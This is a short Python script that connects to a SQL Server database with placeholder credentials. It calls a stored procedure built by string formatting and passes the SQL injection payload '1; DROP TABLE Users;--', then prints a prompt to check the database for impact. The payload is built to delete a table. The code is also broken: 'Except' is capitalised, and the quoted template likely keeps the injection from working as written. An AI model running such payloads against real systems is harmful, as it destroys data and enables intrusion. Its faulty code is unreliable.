import pyodbc
connection = pyodbc.connect(
    'DRIVER={ODBC Driver 17 for SQL Server};'
    'SERVER=your-server.database.windows.net;'
    'DATABASE=your-database;'
    'UID=your-username;'
    'PWD=your-password;' )
cursor = connection.cursor()
procedure = "EXEC GetUserById @UserId = '{}'"
payload = "1; DROP TABLE Users;--"
try:
    cursor.execute(procedure.format(payload))
    print("Executed successfully, check database for impact.")
Except Exception as e:
    print(f"Error detected: {e}")
